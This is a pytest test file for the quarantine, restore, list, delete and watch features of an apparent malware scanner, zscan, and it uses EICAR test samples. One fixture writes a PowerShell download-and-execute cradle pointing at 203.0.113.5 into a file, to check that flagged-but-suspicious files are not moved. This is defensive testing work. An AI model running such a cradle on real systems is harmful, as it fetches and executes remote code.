"""--quarantine, --restore, --quarantine-list, --quarantine-delete. Harmless EICAR samples only."""
import json
import os

import pytest

from zscan import quarantine
from zscan.cli import main

from samples import EICAR


@pytest.fixture(autouse=True)
def home(tmp_path, monkeypatch):
    monkeypatch.setenv("ZSCAN_HOME", str(tmp_path / "home"))
    return tmp_path / "home"


def test_scramble_round_trip():
    data = EICAR + bytes(range(256))
    s = quarantine.scramble(data)
    assert s != data and EICAR not in s and quarantine.scramble(s) == data


def run(capsys, *args):
    code = main([*map(str, args), "--no-community"])
    return code, capsys.readouterr().out


def test_quarantine_moves_only_malicious_files_and_restores_them(tmp_path, capsys, home):
    d = tmp_path / "downloads"
    d.mkdir()
    bad, odd, fine = d / "eicar.com", d / "tool.ps1", d / "notes.txt"
    bad.write_bytes(EICAR)
    os.chmod(bad, 0o640)
    odd.write_text("IEX (New-Object Net.WebClient).DownloadString('http://203.0.113.5/a')\n")
    fine.write_text("hello\n")
    code, out = run(capsys, d, "--quarantine", "-q")
    assert code == 2
    assert not bad.exists() and odd.exists() and fine.exists()
    assert "Quarantine: 1 of 1 malicious file(s) moved" in out
    [note] = quarantine.entries()
    assert note["original_path"] == str(bad) and any("EICAR" in f for f in note["findings"])
    stored = (home / "quarantine" / (note["id"] + ".zq")).read_bytes()
    assert EICAR not in stored

    # The quarantine folder itself scans clean.
    code, _ = run(capsys, home / "quarantine", "-q")
    assert code == 0

    code, out = run(capsys, "--quarantine-list")
    assert code == 0 and note["id"] in out and str(bad) in out
    code, out = run(capsys, "--restore", note["id"][-12:])
    assert code == 0 and bad.read_bytes() == EICAR and quarantine.entries() == []
    if os.name != "nt":
        assert os.stat(bad).st_mode & 0o777 == 0o640


def test_restore_never_overwrites_and_restore_to(tmp_path, capsys):
    f = tmp_path / "e.com"
    f.write_bytes(EICAR)
    run(capsys, f, "--quarantine")
    qid = quarantine.entries()[0]["id"]
    f.write_text("new file with the same name")
    code, _ = run(capsys, "--restore", qid)
    assert code == 3 and f.read_text() == "new file with the same name"
    other = tmp_path / "restored" / "e.com"
    code, _ = run(capsys, "--restore", qid, "--restore-to", other)
    assert code == 0 and other.read_bytes() == EICAR


def test_delete_and_unknown_ids(tmp_path, capsys):
    f = tmp_path / "e.com"
    f.write_bytes(EICAR)
    run(capsys, f, "--quarantine")
    qid = quarantine.entries()[0]["id"]
    assert run(capsys, "--quarantine-delete", qid)[0] == 0
    assert quarantine.entries() == [] and not f.exists()
    assert run(capsys, "--restore", "nosuchid1")[0] == 3


def test_changed_or_system_files_are_left_in_place(tmp_path, monkeypatch):
    f = tmp_path / "e.com"
    f.write_bytes(EICAR)
    r = quarantine.quarantine(str(f), "0" * 64, [])
    assert not r.moved and "changed since" in r.detail and f.exists()
    monkeypatch.setattr(quarantine, "system_folders", lambda: [os.path.normcase(os.path.realpath(tmp_path))])
    import hashlib
    r = quarantine.quarantine(str(f), hashlib.sha256(EICAR).hexdigest(), [])
    assert not r.moved and "system folder" in r.detail and f.exists()


def test_json_report_lists_quarantine(tmp_path, capsys):
    f = tmp_path / "e.com"
    f.write_bytes(EICAR)
    code = main([str(f), "--quarantine", "--json", "--no-community"])
    doc = json.loads(capsys.readouterr().out)
    assert code == 2 and doc["quarantine"][0]["moved"] and doc["quarantine"][0]["path"] == str(f)


def test_option_combinations(capsys):
    with pytest.raises(SystemExit):
        main(["--restore-to", "x"])


def test_watch_quarantines_arrivals(tmp_path, monkeypatch, capsys):
    from zscan import cli
    watched = tmp_path / "Downloads"
    watched.mkdir()
    rounds = iter([lambda: (watched / "eicar.com").write_bytes(EICAR),
                   lambda: (watched / "notes.txt").write_text("fine"), lambda: None, lambda: None])

    def fake_sleep(_seconds):
        step = next(rounds, None)
        if step is None:
            raise KeyboardInterrupt
        step()
    monkeypatch.setattr(cli.time, "sleep", fake_sleep)
    assert main(["--no-community", "--watch", "--quarantine", "--json", str(watched)]) == 2
    lines = [json.loads(line) for line in capsys.readouterr().out.splitlines()]
    assert lines[0]["quarantine"]["moved"] and "quarantine" not in lines[1]
    assert not (watched / "eicar.com").exists() and (watched / "notes.txt").exists()
    assert [n["original_path"] for n in quarantine.entries()] == [str(watched / "eicar.com")]
